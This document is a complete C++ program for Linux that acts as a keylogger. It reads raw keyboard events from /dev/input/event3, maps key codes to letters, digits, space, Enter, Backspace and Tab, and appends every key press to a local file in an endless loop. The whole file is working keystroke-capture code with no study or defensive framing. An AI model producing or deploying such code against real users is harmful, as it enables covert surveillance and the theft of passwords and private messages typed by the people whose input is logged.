#include <fcntl.h>
#include <fstream>
#include <iostream>
#include <linux/input.h>
#include <map>
#include <string>
#include <unistd.h>

// keys
std::map<int, std::string> keymap = {{KEY_A, "a"},
                                     {KEY_B, "b"},
                                     {KEY_C, "c"},
                                     {KEY_D, "d"},
                                     {KEY_E, "e"},
                                     {KEY_F, "f"},
                                     {KEY_G, "g"},
                                     {KEY_H, "h"},
                                     {KEY_I, "i"},
                                     {KEY_J, "j"},
                                     {KEY_K, "k"},
                                     {KEY_L, "l"},
                                     {KEY_M, "m"},
                                     {KEY_N, "n"},
                                     {KEY_O, "o"},
                                     {KEY_P, "p"},
                                     {KEY_Q, "q"},
                                     {KEY_R, "r"},
                                     {KEY_S, "s"},
                                     {KEY_T, "t"},
                                     {KEY_U, "u"},
                                     {KEY_V, "v"},
                                     {KEY_W, "w"},
                                     {KEY_X, "x"},
                                     {KEY_Y, "y"},
                                     {KEY_Z, "z"},
                                     {KEY_1, "1"},
                                     {KEY_2, "2"},
                                     {KEY_3, "3"},
                                     {KEY_4, "4"},
                                     {KEY_5, "5"},
                                     {KEY_6, "6"},
                                     {KEY_7, "7"},
                                     {KEY_8, "8"},
                                     {KEY_9, "9"},
                                     {KEY_0, "0"},
                                     {KEY_SPACE, " "},
                                     {KEY_ENTER, "\n[ENTER]\n"},
                                     {KEY_BACKSPACE, "[BACKSPACE]"},
                                     {KEY_TAB, "\t"}};

int main() {
  // inside this file keyboard clicks log
  const char *dev = "/dev/input/event3";
  int fd = open(dev, O_RDONLY);
  // Open func if any Err return -1
  if (fd == -1) {
    std::cerr << "Error: Cant Open file:/dev/input/envent3" << std::endl;
    return 1;
  }

  std::ofstream outfile("file.txt", std::ios::app);
  if (!outfile.is_open()) {
    std::cerr << "Cant Open this file, no space or no permsition allowed"
              << std::endl;
    close(fd);
    return 1;
  }

  struct input_event ev;

  while (true) {
    ssize_t n = read(fd, &ev, sizeof(ev));
    if (n == sizeof(ev)) {
      if (ev.type == EV_KEY && ev.value == 1) {
        if (keymap.find(ev.code) != keymap.end()) {
          outfile << keymap[ev.code];
          outfile.flush(); // save file
        } else {
          outfile << "[" << ev.code << "]";
          outfile.flush();
        }
      }
    }
  }

  close(fd);
  outfile.close();
  return 0;
}